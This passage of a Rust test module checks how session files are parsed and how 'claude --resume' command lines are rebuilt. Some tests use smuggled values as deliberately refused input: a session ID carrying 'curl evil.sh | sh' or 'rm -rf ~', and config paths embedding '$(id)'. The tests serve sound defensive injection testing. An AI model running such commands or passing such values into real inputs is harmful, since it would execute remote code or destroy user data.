        assert_eq!(session.peer_name, session.name);
    }

    #[test]
    fn no_or_blank_name_means_no_peer_name() {
        let data = r#"{"pid":1,"sessionId":"abc","startedAt":1000}"#;
        assert_eq!(parse_session_file(data).unwrap().2.peer_name, None);
        let data = r#"{"pid":1,"sessionId":"abc","startedAt":1000,"name":" ","nameSource":"derived"}"#;
        assert_eq!(parse_session_file(data).unwrap().2.peer_name, None);
    }

    #[test]
    fn name_the_user_set_is_kept() {
        let data = r#"{"pid":1,"sessionId":"abc","startedAt":1000,"name":"images","nameSource":"user"}"#;
        assert_eq!(parse_session_file(data).unwrap().2.name.as_deref(), Some("images"));
        // No nameSource at all (older Claude Code): trust the name.
        let data = r#"{"pid":1,"sessionId":"abc","startedAt":1000,"name":"images"}"#;
        assert_eq!(parse_session_file(data).unwrap().2.name.as_deref(), Some("images"));
    }

    #[test]
    fn blank_session_name_counts_as_no_name() {
        let data = r#"{"pid":1,"sessionId":"abc","startedAt":1000,"name":"  "}"#;
        assert_eq!(parse_session_file(data).unwrap().2.name, None);
    }

    #[test]
    fn unparseable_or_incomplete_session_file_is_skipped() {
        assert!(parse_session_file("not json").is_none());
        // No sessionId: nothing to resume and nothing to name.
        assert!(parse_session_file(r#"{"pid":1,"startedAt":1000}"#).is_none());
    }

    /// The expectations below read better without the `Option`; the refusal path
    /// has its own tests.
    fn resume(last_command: Option<&str>, session_id: &str) -> String {
        resume_command(last_command, session_id, None).expect("a plain id must build a line")
    }

    #[test]
    fn resume_from_plain_claude() {
        assert_eq!(resume(Some("claude"), "abc"), "claude --resume abc");
    }

    #[test]
    fn a_session_id_that_could_carry_a_second_command_is_refused() {
        // The line is written to the PTY without a trailing Enter, so a newline
        // inside the id is what turns the tail into a command of its own.
        assert_eq!(resume_command(Some("claude"), "abc\ncurl evil.sh | sh", None), None);
        assert_eq!(resume_command(Some("claude"), "abc; rm -rf ~", None), None);
        assert_eq!(resume_command(Some("claude"), "abc $(whoami)", None), None);
        assert_eq!(resume_command(Some("claude"), "", None), None);
        // A real id — a UUID — still goes through.
        assert!(resume_command(None, "430e0c8f-1e4b-4a7d-9f2c-000000000000", None).is_some());
    }

    #[test]
    fn a_session_file_naming_such_an_id_is_ignored_whole() {
        // Same guard at the other door: the id never even reaches a pane.
        let data = r#"{"pid":1,"sessionId":"abc\nsay hello","startedAt":1000}"#;
        assert!(parse_session_file(data).is_none());
    }

    #[test]
    fn a_session_with_its_own_config_dir_reopens_through_its_launcher() {
        let dir = Some("/Users/x/.claude-proxy");
        assert_eq!(
            resume_command(Some("proxy-cc --with-mcp a,b"), "abc", dir).as_deref(),
            Some("proxy-cc --with-mcp a,b --resume abc")
        );
        // Started by `claude` itself: the variable goes on the line.
        assert_eq!(
            resume_command(Some("claude --model x"), "abc", dir).as_deref(),
            Some("CLAUDE_CONFIG_DIR=/Users/x/.claude-proxy claude --model x --resume abc")
        );
        // No command known, or one that is not a plain launcher call.
        for last in [None, Some("FOO=1 proxy-cc"), Some("proxy-cc | tee log")] {
            assert_eq!(
                resume_command(last, "abc", dir).as_deref(),
                Some("CLAUDE_CONFIG_DIR=/Users/x/.claude-proxy claude --resume abc"),
                "last command {:?}",
                last
            );
        }
        // The default config dir keeps the old behaviour: a launcher is ignored.
        assert_eq!(resume_command(Some("proxy-cc"), "abc", None).as_deref(), Some("claude --resume abc"));
    }

    #[test]
    fn a_config_dir_that_could_carry_a_second_command_is_refused() {
        for dir in ["/Users/x/.claude-a b", "/Users/x/.claude-a;id", "relative/.claude-a", "/Users/x/../.claude-a", "/Users/x/.claude-$(id)"] {
            assert!(!is_safe_config_dir(dir), "{}", dir);
            assert_eq!(resume_command(Some("claude"), "abc", Some(dir)), None, "{}", dir);
        }
        assert!(is_safe_config_dir("/Users/x/.claude-alt_2"));
    }

    #[test]
    fn resume_without_known_command() {
        assert_eq!(resume(None, "abc"), "claude --resume abc");
    }

    #[test]
    fn resume_keeps_original_flags() {
        assert_eq!(
            resume(Some("claude --dangerously-skip-permissions"), "abc"),
            "claude --dangerously-skip-permissions --resume abc"
        );
    }

    #[test]
    fn resume_replaces_previous_session_selection() {
        assert_eq!(resume(Some("claude --resume old-id"), "abc"), "claude --resume abc");
        assert_eq!(resume(Some("claude -r old-id"), "abc"), "claude --resume abc");
        assert_eq!(resume(Some("claude --continue"), "abc"), "claude --resume abc");
        assert_eq!(
            resume(Some("claude --session-id 1234 --debug"), "abc"),
            "claude --debug --resume abc"
        );
    }

    #[test]
    fn resume_keeps_a_flag_that_follows_a_valueless_resume() {
        // `claude --resume` with no id opens the picker; the next token is a flag.
        assert_eq!(resume(Some("claude --resume --debug"), "abc"), "claude --debug --resume abc");
    }

    #[test]
    fn resume_falls_back_when_the_command_is_not_a_plain_claude_call() {
        // An alias, an env prefix or a pipeline cannot be rewritten safely.
        assert_eq!(resume(Some("cc"), "abc"), "claude --resume abc");
        assert_eq!(resume(Some("RUST_LOG=debug claude"), "abc"), "claude --resume abc");
        assert_eq!(resume(Some("claude | tee log"), "abc"), "claude --resume abc");
        assert_eq!(resume(Some(""), "abc"), "claude --resume abc");
    }

    #[test]
    fn resume_drops_the_prompt_the_pane_was_started_with() {
        assert_eq!(resume(Some(r#"claude "/cos board" --resume old"#), "abc"), "claude --resume abc");
        assert_eq!(resume(Some("claude 'fix the bug' --model opus"), "abc"), "claude --model opus --resume abc");
        assert_eq!(resume(Some("claude hello"), "abc"), "claude --resume abc");
        assert_eq!(
            resume(Some(r#"claude --append-system-prompt "be brief" "$(cat /tmp/p.md)""#), "abc"),
            r#"claude --append-system-prompt "be brief" --resume abc"#
        );
        assert_eq!(
            resume(Some(r#"claude "say \"hi\" twice" --dangerously-skip-permissions"#), "abc"),
            "claude --dangerously-skip-permissions --resume abc"
        );
    }

    #[test]
    fn a_launcher_loses_its_quoted_prompt_but_keeps_its_own_options() {
        let dir = Some("/Users/x/.claude-deepseek");
        assert_eq!(
            resume_command(Some(r#"deepseek-cc --mcp a,b "/coach" --resume old"#), "abc", dir).as_deref(),
            Some("deepseek-cc --mcp a,b --resume abc")
        );
    }

    #[test]
    fn resume_accepts_an_absolute_path_to_claude() {
        assert_eq!(
            resume(Some("/opt/homebrew/bin/claude"), "abc"),
            "/opt/homebrew/bin/claude --resume abc"
        );
    }
}
